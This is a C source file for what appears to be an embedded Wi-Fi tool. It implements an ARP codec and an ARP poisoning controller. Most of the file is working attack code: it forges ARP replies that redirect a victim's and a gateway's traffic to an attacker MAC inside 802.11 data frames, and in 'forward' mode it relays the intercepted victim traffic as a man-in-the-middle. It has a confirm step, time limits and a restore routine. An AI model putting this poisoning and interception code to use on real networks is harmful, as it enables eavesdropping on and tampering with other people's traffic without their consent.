/*
 * net_arp.c — pure ARP codec and poisoning/restore controller (net_arp.h,
 * AKN-0022, ADR-0071). No ESP-IDF header, no clock, no radio call: the
 * caller supplies timestamps and a TX callback. All bounds and configuration
 * fields are validated before any byte is built or handed out.
 */
#include "net_arp.h"

#include <stdio.h>
#include <string.h>

static void put_u16be(uint8_t *p, uint16_t v)
{
    p[0] = (uint8_t)((v >> 8) & 0xFFu);
    p[1] = (uint8_t)(v & 0xFFu);
}

static uint16_t rd_u16be(const uint8_t *p)
{
    return (uint16_t)(((uint16_t)p[0] << 8) | (uint16_t)p[1]);
}

static void put_u32be(uint8_t *p, uint32_t v)
{
    p[0] = (uint8_t)((v >> 24) & 0xFFu);
    p[1] = (uint8_t)((v >> 16) & 0xFFu);
    p[2] = (uint8_t)((v >> 8) & 0xFFu);
    p[3] = (uint8_t)(v & 0xFFu);
}

static uint32_t rd_u32be(const uint8_t *p)
{
    return ((uint32_t)p[0] << 24) | ((uint32_t)p[1] << 16) | ((uint32_t)p[2] << 8) | (uint32_t)p[3];
}

bool net_arp_ipv4_parse(const char *text, uint32_t *out)
{
    if (text == NULL || out == NULL) {
        return false;
    }
    uint32_t ip = 0u;
    const char *p = text;
    for (int part = 0; part < 4; part++) {
        unsigned val = 0u;
        int digits = 0;
        while (*p >= '0' && *p <= '9') {
            val = val * 10u + (unsigned)(*p - '0');
            if (val > 255u) {
                return false;
            }
            p++;
            digits++;
        }
        if (digits == 0 || digits > 3) {
            return false;
        }
        ip = (ip << 8) | val;
        if (part < 3) {
            if (*p != '.') {
                return false;
            }
            p++;
        }
    }
    if (*p != '\0') {
        return false;
    }
    *out = ip;
    return true;
}

void net_arp_ipv4_format(uint32_t ip, char *out, size_t n)
{
    if (out == NULL || n == 0u) {
        return;
    }
    (void)snprintf(out, n, "%lu.%lu.%lu.%lu", (unsigned long)((ip >> 24) & 0xFFu),
                   (unsigned long)((ip >> 16) & 0xFFu), (unsigned long)((ip >> 8) & 0xFFu),
                   (unsigned long)(ip & 0xFFu));
}

static int hex_val(char c)
{
    if (c >= '0' && c <= '9') {
        return c - '0';
    }
    if (c >= 'a' && c <= 'f') {
        return c - 'a' + 10;
    }
    if (c >= 'A' && c <= 'F') {
        return c - 'A' + 10;
    }
    return -1;
}

bool net_arp_mac_parse(const char *text, uint8_t out[NET_L2_MAC_LEN])
{
    if (text == NULL || out == NULL) {
        return false;
    }
    if (strlen(text) != 17u) {
        return false;
    }
    for (size_t i = 0; i < NET_L2_MAC_LEN; i++) {
        int hi = hex_val(text[i * 3u]);
        int lo = hex_val(text[i * 3u + 1u]);
        if (hi < 0 || lo < 0) {
            return false;
        }
        if (i < NET_L2_MAC_LEN - 1u && text[i * 3u + 2u] != ':') {
            return false;
        }
        out[i] = (uint8_t)((hi << 4) | lo);
    }
    return true;
}

void net_arp_mac_format(const uint8_t mac[NET_L2_MAC_LEN], char *out, size_t n)
{
    if (mac == NULL || out == NULL || n == 0u) {
        return;
    }
    (void)snprintf(out, n, "%02x:%02x:%02x:%02x:%02x:%02x", mac[0], mac[1], mac[2], mac[3], mac[4],
                   mac[5]);
}

size_t net_arp_build(uint16_t op, const uint8_t sha[NET_ARP_HLEN], uint32_t spa,
                     const uint8_t tha[NET_ARP_HLEN], uint32_t tpa, uint8_t *out, size_t cap)
{
    if (out == NULL || sha == NULL || tha == NULL || cap < NET_ARP_PKT_LEN) {
        return 0u;
    }
    if (op != NET_ARP_OP_REQUEST && op != NET_ARP_OP_REPLY) {
        return 0u;
    }
    put_u16be(&out[0], NET_ARP_HTYPE_ETH);
    put_u16be(&out[2], NET_ARP_PTYPE_IPV4);
    out[4] = NET_ARP_HLEN;
    out[5] = NET_ARP_PLEN;
    put_u16be(&out[6], op);
    memcpy(&out[8], sha, NET_ARP_HLEN);
    put_u32be(&out[14], spa);
    memcpy(&out[18], tha, NET_ARP_HLEN);
    put_u32be(&out[24], tpa);
    return NET_ARP_PKT_LEN;
}

bool net_arp_parse(const uint8_t *buf, size_t len, net_arp_msg_t *out)
{
    if (buf == NULL || out == NULL || len < NET_ARP_PKT_LEN) {
        return false;
    }
    uint16_t htype = rd_u16be(&buf[0]);
    uint16_t ptype = rd_u16be(&buf[2]);
    uint8_t hlen = buf[4];
    uint8_t plen = buf[5];
    uint16_t op = rd_u16be(&buf[6]);
    if (htype != NET_ARP_HTYPE_ETH || ptype != NET_ARP_PTYPE_IPV4 || hlen != NET_ARP_HLEN ||
        plen != NET_ARP_PLEN || (op != NET_ARP_OP_REQUEST && op != NET_ARP_OP_REPLY)) {
        return false;
    }
    memset(out, 0, sizeof(*out));
    out->htype = htype;
    out->ptype = ptype;
    out->hlen = hlen;
    out->plen = plen;
    out->op = op;
    memcpy(out->sha, &buf[8], NET_ARP_HLEN);
    out->spa = rd_u32be(&buf[14]);
    memcpy(out->tha, &buf[18], NET_ARP_HLEN);
    out->tpa = rd_u32be(&buf[24]);
    return true;
}

bool net_arp_parse_frame(const uint8_t *frame, size_t len, net_arp_msg_t *out)
{
    net_l2_data_t d;
    if (!net_l2_parse_data(frame, len, &d) || !d.has_snap || d.ethertype != NET_L2_ETHERTYPE_ARP) {
        return false;
    }
    return net_arp_parse(d.payload, d.payload_len, out);
}

/* ---- poisoning controller ---------------------------------------------------------------- */

static bool mac_is_zero(const uint8_t mac[NET_L2_MAC_LEN])
{
    for (size_t i = 0; i < NET_L2_MAC_LEN; i++) {
        if (mac[i] != 0u) {
            return false;
        }
    }
    return true;
}

static bool mac_is_unicast(const uint8_t mac[NET_L2_MAC_LEN])
{
    return !mac_is_zero(mac) && (mac[0] & 0x01u) == 0u;
}

static bool mac_eq(const uint8_t a[NET_L2_MAC_LEN], const uint8_t b[NET_L2_MAC_LEN])
{
    return memcmp(a, b, NET_L2_MAC_LEN) == 0;
}

static bool cfg_valid(const net_arp_cfg_t *cfg)
{
    if (cfg->mode != NET_ARP_MODE_POISON_ONLY && cfg->mode != NET_ARP_MODE_FORWARD) {
        return false;
    }
    if (cfg->channel < 1u || cfg->channel > 14u) {
        return false;
    }
    if (cfg->interval_ms < NET_ARP_MIN_INTERVAL_MS || cfg->interval_ms > NET_ARP_MAX_INTERVAL_MS) {
        return false;
    }
    if (cfg->duration_ms < NET_ARP_MIN_DURATION_MS || cfg->duration_ms > NET_ARP_MAX_DURATION_MS) {
        return false;
    }
    if (cfg->victim_ip == 0u || cfg->gateway_ip == 0u || cfg->victim_ip == cfg->gateway_ip) {
        return false;
    }
    if (!mac_is_unicast(cfg->victim_mac) || !mac_is_unicast(cfg->gateway_mac) ||
        !mac_is_unicast(cfg->attacker_mac)) {
        return false;
    }
    if (mac_eq(cfg->victim_mac, cfg->gateway_mac) || mac_eq(cfg->attacker_mac, cfg->victim_mac) ||
        mac_eq(cfg->attacker_mac, cfg->gateway_mac)) {
        return false;
    }
    return true;
}

void net_arp_ctrl_init(net_arp_ctrl_t *c)
{
    if (c != NULL) {
        memset(c, 0, sizeof(*c));
        c->state = NET_ARP_STATE_IDLE;
        c->stop_reason = NET_ARP_STOP_NONE;
    }
}

void net_arp_ctrl_reset(net_arp_ctrl_t *c)
{
    net_arp_ctrl_init(c);
}

akn_err_t net_arp_ctrl_confirm(net_arp_ctrl_t *c, const net_arp_cfg_t *cfg)
{
    if (c == NULL || cfg == NULL) {
        return AKN_ERR_INVALID_ARG;
    }
    if (c->state == NET_ARP_STATE_CONFIRMED || c->state == NET_ARP_STATE_RUNNING) {
        return AKN_ERR_STATE;
    }
    if (!cfg_valid(cfg)) {
        return AKN_ERR_INVALID_ARG;
    }
    memset(c, 0, sizeof(*c));
    c->cfg = *cfg;
    c->state = NET_ARP_STATE_CONFIRMED;
    c->stop_reason = NET_ARP_STOP_NONE;
    return AKN_OK;
}

akn_err_t net_arp_ctrl_start(net_arp_ctrl_t *c, uint64_t now_us)
{
    if (c == NULL) {
        return AKN_ERR_INVALID_ARG;
    }
    if (c->state != NET_ARP_STATE_CONFIRMED) {
        return AKN_ERR_STATE;
    }
    c->state = NET_ARP_STATE_RUNNING;
    c->stop_reason = NET_ARP_STOP_NONE;
    c->started_us = now_us;
    c->next_due_us = now_us;
    c->last_tick_us = now_us;
    c->poison_sent = 0u;
    c->poison_errors = 0u;
    c->restore_sent = 0u;
    c->restore_errors = 0u;
    c->restore_attempted = false;
    c->restore_ok = false;
    c->rx_frames = 0u;
    c->forwarded = 0u;
    c->forward_errors = 0u;
    c->elapsed_ms = 0u;
    c->remaining_ms = c->cfg.duration_ms;
    return AKN_OK;
}

/* Build one ARP reply wrapped in an 802.11 data frame. */
static size_t build_l2_reply(bool from_ds, const uint8_t addr1[NET_L2_MAC_LEN],
                             const uint8_t addr2[NET_L2_MAC_LEN],
                             const uint8_t addr3[NET_L2_MAC_LEN], const uint8_t sha[NET_L2_MAC_LEN],
                             uint32_t spa, const uint8_t tha[NET_L2_MAC_LEN], uint32_t tpa,
                             uint8_t *out, size_t cap)
{
    uint8_t arp[NET_ARP_PKT_LEN];
    size_t alen = net_arp_build(NET_ARP_OP_REPLY, sha, spa, tha, tpa, arp, sizeof arp);
    if (alen != NET_ARP_PKT_LEN) {
        return 0u;
    }
    return net_l2_build_data(!from_ds, from_ds, addr1, addr2, addr3, 0u, NET_L2_ETHERTYPE_ARP, arp,
                             alen, out, cap);
}

/*
 * Poison pair (restore = false):
 *   victim:  FromDS  addr1=victim  addr2=gateway addr3=attacker
 *            ARP reply "gateway_ip is at attacker_mac" to victim
 *   gateway: ToDS    addr1=gateway addr2=attacker addr3=gateway
 *            ARP reply "victim_ip is at attacker_mac" to gateway
 * Restore pair (restore = true) carries the real LAN mappings:
 *   victim:  FromDS  addr1=victim  addr2=gateway addr3=gateway
 *            ARP reply "gateway_ip is at gateway_mac" to victim
 *   gateway: ToDS    addr1=gateway addr2=victim addr3=gateway
 *            ARP reply "victim_ip is at victim_mac" to gateway
 */
static size_t build_poison_frame(const net_arp_ctrl_t *c, bool to_victim, bool restore,
                                 uint8_t *out, size_t cap)
{
    const net_arp_cfg_t *cfg = &c->cfg;
    if (to_victim) {
        if (!restore) {
            return build_l2_reply(true, cfg->victim_mac, cfg->gateway_mac, cfg->attacker_mac,
                                  cfg->attacker_mac, cfg->gateway_ip, cfg->victim_mac,
                                  cfg->victim_ip, out, cap);
        }
        return build_l2_reply(true, cfg->victim_mac, cfg->gateway_mac, cfg->gateway_mac,
                              cfg->gateway_mac, cfg->gateway_ip, cfg->victim_mac, cfg->victim_ip,
                              out, cap);
    }
    if (!restore) {
        return build_l2_reply(false, cfg->gateway_mac, cfg->attacker_mac, cfg->gateway_mac,
                              cfg->attacker_mac, cfg->victim_ip, cfg->gateway_mac, cfg->gateway_ip,
                              out, cap);
    }
    return build_l2_reply(false, cfg->gateway_mac, cfg->victim_mac, cfg->gateway_mac,
                          cfg->victim_mac, cfg->victim_ip, cfg->gateway_mac, cfg->gateway_ip, out,
                          cap);
}

static akn_err_t send_pair(net_arp_ctrl_t *c, bool restore, net_arp_tx_fn tx, void *ctx)
{
    akn_err_t first_err = AKN_OK;
    for (int side = 0; side < 2; side++) {
        uint8_t frame[NET_ARP_FRAME_MAX];
        size_t n = build_poison_frame(c, side == 0, restore, frame, sizeof frame);
        akn_err_t err;
        if (n == 0u) {
            err = AKN_ERR_INVALID_ARG;
        } else {
            err = tx(ctx, frame, n);
        }
        if (restore) {
            if (err == AKN_OK) {
                c->restore_sent++;
            } else {
                c->restore_errors++;
            }
        } else {
            if (err == AKN_OK) {
                c->poison_sent++;
            } else {
                c->poison_errors++;
            }
        }
        if (err != AKN_OK && first_err == AKN_OK) {
            first_err = err;
        }
    }
    return first_err;
}

static void send_restore(net_arp_ctrl_t *c, net_arp_tx_fn tx, void *ctx)
{
    if (tx == NULL) {
        c->restore_attempted = false;
        c->restore_ok = false;
        return;
    }
    c->restore_attempted = true;
    for (uint32_t i = 0; i < NET_ARP_RESTORE_REPEATS; i++) {
        (void)send_pair(c, true, tx, ctx);
    }
    c->restore_ok = c->restore_errors == 0u && c->restore_sent == 2u * NET_ARP_RESTORE_REPEATS;
}

static void finish_with(net_arp_ctrl_t *c, uint64_t now_us, net_arp_stop_reason_t reason,
                        net_arp_tx_fn tx, void *ctx)
{
    uint64_t elapsed_us = now_us >= c->started_us ? now_us - c->started_us : 0u;
    uint64_t duration_us = (uint64_t)c->cfg.duration_ms * 1000u;
    if (elapsed_us > duration_us) {
        elapsed_us = duration_us;
    }
    c->elapsed_ms = (uint32_t)(elapsed_us / 1000u);
    c->remaining_ms = c->cfg.duration_ms - c->elapsed_ms;
    c->last_tick_us = now_us;
    send_restore(c, tx, ctx);
    c->stop_reason = reason;
    c->state = NET_ARP_STATE_STOPPED;
}

akn_err_t net_arp_ctrl_tick(net_arp_ctrl_t *c, uint64_t now_us, net_arp_tx_fn tx, void *ctx)
{
    if (c == NULL || tx == NULL) {
        return AKN_ERR_INVALID_ARG;
    }
    if (c->state != NET_ARP_STATE_RUNNING) {
        return AKN_ERR_STATE;
    }
    if (now_us < c->started_us) {
        return AKN_ERR_INVALID_ARG;
    }

    uint64_t elapsed_us = now_us - c->started_us;
    uint64_t duration_us = (uint64_t)c->cfg.duration_ms * 1000u;
    if (elapsed_us >= duration_us) {
        bool stalled = elapsed_us > duration_us + (uint64_t)NET_ARP_TIMEOUT_GRACE_MS * 1000u;
        finish_with(c, now_us, stalled ? NET_ARP_STOP_TIMEOUT : NET_ARP_STOP_DONE, tx, ctx);
        return AKN_OK;
    }

    c->last_tick_us = now_us;
    c->elapsed_ms = (uint32_t)(elapsed_us / 1000u);
    c->remaining_ms = (uint32_t)((duration_us - elapsed_us) / 1000u);

    if (now_us >= c->next_due_us) {
        akn_err_t err = send_pair(c, false, tx, ctx);
        c->next_due_us = now_us + (uint64_t)c->cfg.interval_ms * 1000u;
        if (err != AKN_OK) {
            finish_with(c, now_us, NET_ARP_STOP_ERROR, tx, ctx);
            return err;
        }
    }
    return AKN_OK;
}

bool net_arp_ctrl_stop(net_arp_ctrl_t *c, uint64_t now_us, net_arp_stop_reason_t reason,
                       net_arp_tx_fn tx, void *ctx)
{
    if (c == NULL) {
        return false;
    }
    if (c->state == NET_ARP_STATE_CONFIRMED) {
        c->state = NET_ARP_STATE_IDLE;
        c->stop_reason = NET_ARP_STOP_NONE;
        return true;
    }
    if (c->state != NET_ARP_STATE_RUNNING) {
        return false;
    }
    if (reason == NET_ARP_STOP_NONE) {
        reason = NET_ARP_STOP_USER;
    }
    finish_with(c, now_us, reason, tx, ctx);
    return true;
}

bool net_arp_ctrl_stop_user(net_arp_ctrl_t *c, uint64_t now_us, net_arp_tx_fn tx, void *ctx)
{
    return net_arp_ctrl_stop(c, now_us, NET_ARP_STOP_USER, tx, ctx);
}

akn_err_t net_arp_ctrl_forward(net_arp_ctrl_t *c, const uint8_t *frame, size_t len,
                               net_arp_tx_fn tx, void *ctx)
{
    if (c == NULL || frame == NULL || len == 0u || tx == NULL) {
        return AKN_ERR_INVALID_ARG;
    }
    if (c->state != NET_ARP_STATE_RUNNING) {
        return AKN_ERR_STATE;
    }
    net_l2_data_t d;
    if (!net_l2_parse_data(frame, len, &d)) {
        return AKN_OK; /* not a parseable data frame: ignore */
    }
    if (d.addr2 == NULL || d.addr3 == NULL) {
        return AKN_OK;
    }
    if (mac_eq(d.addr2, c->cfg.attacker_mac)) {
        return AKN_OK; /* loop guard: never re-forward our own transmissions */
    }
    if (!d.to_ds || d.from_ds || !mac_eq(d.addr2, c->cfg.victim_mac) ||
        !mac_eq(d.addr3, c->cfg.gateway_mac)) {
        return AKN_OK; /* not victim -> gateway */
    }
    c->rx_frames++;
    if (c->cfg.mode != NET_ARP_MODE_FORWARD) {
        return AKN_OK; /* poison-only: counted, not forwarded */
    }
    if (!d.has_snap) {
        c->forward_errors++;
        return AKN_ERR_INVALID_ARG;
    }
    if (d.payload_len > NET_L2_MAX_PAYLOAD) {
        c->forward_errors++;
        return AKN_ERR_INVALID_ARG;
    }
    uint8_t out[NET_L2_FRAME_MAX];
    size_t n =
        net_l2_build_data(true, false, c->cfg.gateway_mac, c->cfg.attacker_mac, d.addr3, d.seq_ctrl,
                          d.ethertype, d.payload, d.payload_len, out, sizeof out);
    if (n == 0u) {
        c->forward_errors++;
        return AKN_ERR_INVALID_ARG;
    }
    akn_err_t err = tx(ctx, out, n);
    if (err != AKN_OK) {
        c->forward_errors++;
        return err;
    }
    c->forwarded++;
    return AKN_OK;
}

const char *net_arp_state_str(net_arp_state_t state)
{
    switch (state) {
        case NET_ARP_STATE_IDLE:
            return "idle";
        case NET_ARP_STATE_CONFIRMED:
            return "confirmed";
        case NET_ARP_STATE_RUNNING:
            return "running";
        case NET_ARP_STATE_STOPPED:
            return "stopped";
    }
    return "?";
}

const char *net_arp_stop_reason_str(net_arp_stop_reason_t reason)
{
    switch (reason) {
        case NET_ARP_STOP_NONE:
            return "none";
        case NET_ARP_STOP_DONE:
            return "done";
        case NET_ARP_STOP_USER:
            return "user";
        case NET_ARP_STOP_ERROR:
            return "error";
        case NET_ARP_STOP_TIMEOUT:
            return "timeout";
    }
    return "?";
}

const char *net_arp_mode_str(net_arp_mode_t mode)
{
    switch (mode) {
        case NET_ARP_MODE_POISON_ONLY:
            return "poison-only";
        case NET_ARP_MODE_FORWARD:
            return "forward";
    }
    return "unknown";
}
